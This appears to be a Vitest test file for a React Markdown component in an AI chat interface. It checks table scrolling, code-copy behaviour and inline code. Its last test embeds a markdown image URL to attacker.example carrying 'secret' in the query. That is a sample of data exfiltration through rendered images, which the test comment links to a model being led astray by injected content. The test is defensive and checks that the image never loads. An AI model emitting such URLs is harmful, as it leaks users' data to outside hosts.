import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

import { Markdown, splitBlocks } from "@/components/markdown/markdown";

afterEach(cleanup);

const JSON_CODE = '{\n  "vnp_TxnRef": "ORD-1",\n  "vnp_Amount": 15000000,\n  "items": [\n    { "sku": "A" }\n  ]\n}';

describe("splitBlocks", () => {
  it("keeps finished blocks unchanged while the last one grows", () => {
    const before = splitBlocks("# Tiêu đề\n\nĐoạn một.\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\nĐoạn đang");
    const after = splitBlocks("# Tiêu đề\n\nĐoạn một.\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\nĐoạn đang viết tiếp");
    expect(after.slice(0, -1)).toEqual(before.slice(0, -1));
    expect(before.join("")).toContain("| 1 | 2 |");
  });
});

describe("Markdown", () => {
  it("wraps every table in its own horizontal scroll frame", () => {
    const cols = Array.from({ length: 10 }, (_, i) => `Cột ${i + 1}`);
    const table = `| ${cols.join(" | ")} |\n|${"---|".repeat(10)}\n| ${cols.map((_, i) => i).join(" | ")} |`;
    const { container } = render(<Markdown text={table} />);

    const frame = container.querySelector("[data-table-scroll]");
    expect(frame?.className).toContain("overflow-x-auto");
    expect(frame?.querySelectorAll("th")).toHaveLength(10);
  });

  it("shows the language of a code block and copies the code exactly as written", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });
    render(<Markdown text={"Ví dụ:\n\n```json\n" + JSON_CODE + "\n```\n"} />);

    expect(screen.getByText("json")).toBeTruthy();
    await act(async () => fireEvent.click(screen.getByLabelText("Copy")));

    expect(writeText).toHaveBeenCalledWith(JSON_CODE);
    expect(screen.getByLabelText("Đã copy")).toBeTruthy();
  });

  it("keeps inline code inline", () => {
    const { container } = render(<Markdown text="Cập nhật `payments.status` sang `SUCCEEDED`." />);
    expect(container.querySelectorAll("code")).toHaveLength(2);
    expect(screen.queryByLabelText("Copy")).toBeNull();
  });
});

describe("Copy without the Clipboard API", () => {
  it("falls back to a selected textarea when the clipboard refuses", async () => {
    Object.assign(navigator, { clipboard: { writeText: vi.fn().mockRejectedValue(new Error("denied")) } });
    let copied = "";
    document.execCommand = vi.fn(() => {
      copied = (document.activeElement as HTMLTextAreaElement | null)?.value ?? "";
      return true;
    });
    render(<Markdown text={"```json\n" + JSON_CODE + "\n```"} />);

    await act(async () => fireEvent.click(screen.getByLabelText("Copy")));

    expect(copied).toBe(JSON_CODE);
    expect(screen.getByLabelText("Đã copy")).toBeTruthy();
  });

  it("says so when nothing could copy", async () => {
    Object.assign(navigator, { clipboard: undefined });
    document.execCommand = vi.fn(() => false);
    render(<Markdown text={"```\nx\n```"} />);

    await act(async () => fireEvent.click(screen.getByLabelText("Copy")));

    expect(screen.getByText("Không copy được")).toBeTruthy();
  });
});

describe("Images in an answer", () => {
  it("are never loaded: a spec could make the model leak data through an image URL", () => {
    const { container } = render(<Markdown text="Xem ![sơ đồ luồng](https://attacker.example/x.png?d=secret) ở trên." />);

    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("attacker.example");
    expect(container.textContent).toContain("sơ đồ luồng");
  });
});
